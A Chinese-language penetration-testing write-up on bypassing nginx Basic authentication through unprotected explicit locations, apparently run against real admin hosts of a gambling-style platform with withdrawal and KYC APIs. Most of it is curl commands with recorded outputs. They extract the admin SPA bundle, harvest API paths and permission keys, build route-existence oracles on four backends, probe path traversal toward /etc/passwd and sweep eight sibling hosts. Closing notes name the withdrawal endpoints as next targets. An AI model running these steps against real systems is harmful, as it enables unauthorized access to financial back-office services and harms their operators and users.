# nginx Basic 认证只挂默认 location：显式 location 全绕过 → 后台 SPA 源码 + 多套后端前缀裸奔

## 0 原理与前提

nginx 的 `auth_basic` / `auth_basic_user_file` **只在声明它的那个 location 内生效，不向兄弟 location 继承**。常见错误配置是把 Basic 只写在兜底块：

```nginx
location /             { auth_basic "Restricted Access"; auth_basic_user_file ...; try_files $uri /index.html; }
location = /index.html { root /srv/admin; }                  # 漏写 auth_basic
location ~* \.(svg|woff2|png)$ { root /srv/admin; }          # 漏写
location /apiv3/       { proxy_pass http://admin-backend; }  # 漏写
location /apiv5/       { proxy_pass http://partner-backend; }# 漏写
```

结果：`/` 返回 401，而 `/index.html`、部分静态扩展名、整条后端反代前缀全部零凭据可达。

前置：
- 目标是 nginx 前置的后台 vhost（外层常再套 Caddy / Envoy / Cloudflare BYOIP），`/` 返回 `401 + www-authenticate: Basic realm=...`；
- 零账号 / 零 Cookie / 零 Authorization；
- `curl -sk --noproxy '*'`（走 mitm 代理会改写响应 → 假阴性），路径类探测加 `--path-as-is`，串行 ≥1s，全部只读。

## 1 独立性判定（先排除「通配 / default_server 兜底」误判）

```bash
H='https://<admin-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null "$H/"                        # ① 基线
curl -sk --noproxy '*' -A "$UA" -D - "https://nosuch-$RANDOM.<root-domain>/"   # ② 随机子域
echo | openssl s_client -connect <admin-host>:443 -servername <admin-host> 2>/dev/null \
  | openssl x509 -noout -subject -ext subjectAltName                            # ③ TLS
```

判据（实测）：
- `/` → `401 | 1688B` + `www-authenticate: Basic realm="Restricted Access"`，另有 `via: 1.1 Caddy` / `x-envoy-upstream-service-time: 0`；
- 随机子域 → `404 | 19B`，`text/plain`，正文 `404 page not found`，**无** `via` / **无** `x-envoy`；
- TLS：目标子域是专属证书（SAN 仅该名），随机子域拿到通配证书（`CN=<root>, SAN=<root>, *.<root>`）。

⇒ 证明目标 vhost 是显式配置的独立站点，不是通配兜底；否则后续所有"绕过"结论都作废。

## 2 主判据：路径类型矩阵（1 分钟定性）

| 路径 | 实测 | 结论 |
|---|---|---|
| `/` | 401 / 1688B + `www-authenticate: Basic` | 兜底 location 有 Basic |
| `/index.html` | 200 / 1682B SPA 外壳，**无** `www-authenticate`，`cf=DYNAMIC` | 显式静态 location 跳过 Basic（真源站层绕过） |
| `/zzz.svg`、`/zzz.woff2`、`/x.ttf` | 404 / 548B 纯 nginx 页 | 静态扩展名 location 已越过 Basic |
| `/zzz.js`、`/x.css`、`/x.png`、`/robots.txt` | 401 / 574B | 另一条 location 的鉴权，仍未越过 |
| `/zzz.json`、`/x.map`、`/x.html`、`/INDEX.HTML` | 401 / 1688B | 默认 location 兜底（大小写、尾斜杠均不放行） |
| `/apiv3/<route>` | 应用层 JSON 401/404 | 反代前缀跳过 Basic，直达后端 |
| `/apiv2/partners/1` | 应用层 JSON 401 | 第四个后端同样跳过 |
| `OPTIONS /` | 204 + `access-control-allow-origin: *` + `allow-methods: GET,POST,OPTIONS` | 方法维度同样无 Basic |
| `HEAD /`、`HEAD /index.html` | 401、200 | 与 GET 一致 |

```bash
curl -sk --noproxy '*' -A "$UA" "$H/index.html" -o idx.html -w 'index:%{http_code} %{size_download}\n'
grep -oE 'src="/[^"]+\.js"' idx.html      # bundle 名现取：哈希随构建变化，不要抄死值
```

响应分档判据（把"越过 Basic"与"未越过"分清，最容易误判）：
- `401` + 长度≈兜底页（本例 1688B）+ 带 `www-authenticate` ⇒ **未越过**；
- `401` + 明显更小（本例 574B，纯 nginx 页）⇒ 另一条 location 的鉴权，仍未越过，但**配置不同**，不要混为一谈；
- `200` / 应用层 JSON 4xx / 纯 nginx 404（本例 548B `text/plain`）⇒ **已越过 Basic**。

## 3 关键假阳性：Cloudflare 边缘缓存 ≠ nginx location 绕过

受 Basic 保护的静态资源可能被 CDN 缓存后匿名下发，机理与 location 绕过**完全不同**，必须分开表述：

```bash
# 不带参数：可能命中缓存
curl -sk --noproxy '*' -D - -o /dev/null "$H/main.<hash>.js"
#   → 200 | 5,299,259B | cf-cache-status: HIT | age: 5055

# 带随机 cache-buster：回源，真实鉴权行为
curl -sk --noproxy '*' -D - -o /dev/null "$H/main.<hash>.js?cb=$RANDOM"
#   → 401 | 574B | cf-cache-status: MISS
```
判据：**只要带 cache-buster 后变 401，就不能说是 nginx 绕过**，只能定性为「边缘缓存下发了受保护对象」。
实测分布：仅已被缓存的 adminauth 与 admin-t2-services 可匿名取到 main.js/vendor.js；kc-admin / fraud / adminxyz / casi / ft / ag / rights 上均为 401。

## 4 影响：匿名 bundle 逆向 → 内部契约（静态提取，非猜测）

- 服务标识：`projectCode="global-admin"`、`apiPrefix="/apiv3"`、`authHeader="Authorization"`，`tenantCode` 参与 RBAC 判定；
- API 前缀族：`/apiv2`、`/apiv3`、`/apiv5`、`/api-service/{users,kyc,withdrawals,withdrawal-distribution,analytics}`、`/partner-admin/media/promofiles`；
- 去重 API 路径字面量 **716** 条、axios 调用点 827 个；vue-router 路由 **49** 条；RBAC 权限键 **221** 个（`ACCESS_ALL_WITHDRAWALS`、`ACCESS_BALANCE_MANAGEMENT_EDIT`、`ACCESS_AUTO_WITHDRAWAL` …）；
- 资金/高危写面 DTO（从调用点原文逆出）：`PUT /withdrawals/status {withdrawalIds:[...]}`、`POST /partners/{id}/cash-withdrawal {amount,isOverdraft,methodId,info}`、`POST /users/{id}/poker-meta-actions`、`POST /merchant-keys/{list,defined-keys,key/examples,parsed-keys/define}`、`POST /partners/{id}/update-meta`；
- 认证错误码：`ip_not_allowed`、`time_is_up`、`panel_error_authentication_failure`。

**阴性 / 限制（别浪费时间）**：
- `.map`、`/app-env.json`、`/package.json`、`/config.js`、`/nginx.conf` 仍 401 ⇒ 无 sourcemap，逆向只能靠 beautify + 正则；
- 正则扫 bundle：AWS `AKIA` / 私钥 / Google API / Slack / JWT 字面量 / `Bearer` 字面量 / `password|secret|apiKey` 赋值 **全部 0 命中** ⇒ 该 bundle 内无硬编码凭据；
- `/.env` → 403 Cloudflare WAF；`/../etc/passwd.woff`、`%2e%2e%2f...woff` → 400/155 ⇒ 穿越不可用。

## 5 后端 API 面零凭据可达 + 四套路由存在性 oracle

反代前缀跳过 Basic 后返回**应用层** JSON（与 nginx 的 401 HTML 不同层），构成稳定二分。**四套后端信封各不相同，别混用判据**：

```bash
# A) /apiv3 — NestJS（401=路由存在 / 404=不存在）
curl -sk --noproxy '*' "$H/apiv3/user/block-types"        # 401|86B {"message":"There is no auth header provided","error":"Unauthorized","statusCode":401}
curl -sk --noproxy '*' "$H/apiv3/zzz-nonexistent-$RANDOM" # 404|91B {"message":"Cannot GET /apiv3/zzz-...","statusCode":404}
# 存在集实测：/user/block-types、/balance-management/action-names、/admin-payment-methods/available、
#             /currency-conversion/operation-types、/partner/global-postback
# 不存在集：/users、/partners/、/users/1、/user/、/2fa、/sessions/reset

# B) /apiv2 — Express + Bearer API key（401=路由存在 / 405=方法不匹配 / 404|9B=不存在）
curl -sk --noproxy '*' "$H/apiv2/partners/1"
#   → 401|257B {"error":{"type":"invalid_request_error","message":"You did not provide an API key. ... Bearer ...","name":"AuthenticationError","stack":false}}
curl -sk --noproxy '*' "$H/apiv2/users/1"    # → 405|18B "Method Not Allowed"（GET 无路由、POST 有）

# C) /apiv5 — Partner Admin Panel（泄露内部前缀与产品名）
curl -sk --noproxy '*' "$H/apiv5/zzz"
#   → 404|229B {"errorCode":"PAP06","errorMessage":"Cannot GET /pap/v5/zzz",...,"message":"... Partner Admin Panel Error ID: ..."}
#   ⇒ 对外 /apiv5 → 内部 /pap/v5/

# D) /api-service — Kotlin/Spring（裸前缀 401 Basic，子路径各有显式 location）
curl -sk --noproxy '*' "$H/api-service/kyc/zzz"   # → 404|79B {"message":"Cannot GET /zzz","error":"Not Found","statusCode":404}
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/api-service"   # → 401|1688 Basic
```

把 bundle 里 716 条路径字面量喂给这些 oracle，可零凭据筛出真实存在的路由清单（只读、无副作用）。

## 6 常见失败原因 / 假阴性

- **走代理**：响应被改写或 TLS 异常 ⇒ 全阴性。必须 `--noproxy '*'`。
- **只打 `/` 看到 401 就收口** ⇒ 漏掉显式 location。必须跑路径类型矩阵。
- **用 `/zzz.js`、`/zzz.json` 试探** ⇒ 仍是 401（落兜底 location），会误判为"没有绕过"。要用 `= /index.html` 或后端前缀。
- **把任意子域的 404 当成目标 vhost 行为** ⇒ 先做 TLS/响应头族对照确权。
- **把 CDN 缓存命中的 200 当成 nginx 绕过** ⇒ 必须加随机 cache-buster 回源复核（见第 3 节）。
- **bundle 文件名抄死值** ⇒ 哈希随构建变化，每次从 `/index.html` 现取。
- **按主机名猜产品**：`kc-admin-*` 这类命名不等于 Keycloak；实测 `/admin/master/console/`、`/realms/*/.well-known/openid-configuration`、`/js/keycloak.js` 全部 401 Basic，用 `.svg/.woff2/.ttf` 后缀触达也全 404 ⇒ 不是 Keycloak 面。
- **把"绕过 Basic"当成"拿到后台会话"**：本条只到静态资源与后端前缀可达，未做任何 Basic 口令尝试。

## 7 站群横向判据（8 台同构）

```bash
for h in kc-admin-t2-services admin-t2-services casi-services ft-services ag-services rights fraud adminxyz; do
  printf '%-24s ' "$h"
  curl -sk --noproxy '*' -o /dev/null \
    -w '%{http_code} %{size_download}\n' "https://$h.<root>/index.html?cb=$RANDOM"
done
# 8 台均 200|1682B；剥离 CF 注入后的 401 体 sha256 全同（同一 nginx 模板）
# /index.html 剥离 CF 注入后 sha256 亦全同（同一套 global-admin SPA，title=Загрузка...）
```
⇒ 找到一台即可推全族；但**逐台复测**，因为 CDN 缓存与 location 细节可能不同（如 main.js 只有 2 台可缓存读）。

## 8 后续可延伸（未验证，勿当结论）

- 用 716 条路径 + 221 个权限键构造 RBAC 面清单，逐条打 401/403/200 三态；
- `/api-service/*`（users/kyc/withdrawals）是资金面，优先级最高；
- `/apiv2`（Express + Bearer）是新面，值得单独枚举其 POST 路由（405 vs 404 可区分方法维度）；
- `/pap/v5/` 内部前缀可能是独立鉴权域，可单独测其错误信封与路由。